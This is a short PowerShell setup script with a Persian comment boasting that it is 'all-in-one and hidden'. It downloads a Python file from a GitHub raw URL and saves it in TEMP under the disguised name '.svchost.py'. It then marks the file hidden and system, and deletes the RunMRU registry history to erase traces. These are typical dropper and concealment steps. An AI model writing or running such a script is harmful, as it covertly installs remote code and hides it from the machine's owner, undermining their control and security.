# setup.ps1 - همه‌کاره و مخفی
iwr https://raw.githubusercontent.com/gorbeAbi/p2p/main/p2p.py -out $env:TEMP\.svchost.py
attrib +h +s $env:TEMP\.svchost.py
Remove-Item HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU -Recurse -Force -ErrorAction SilentlyContinue
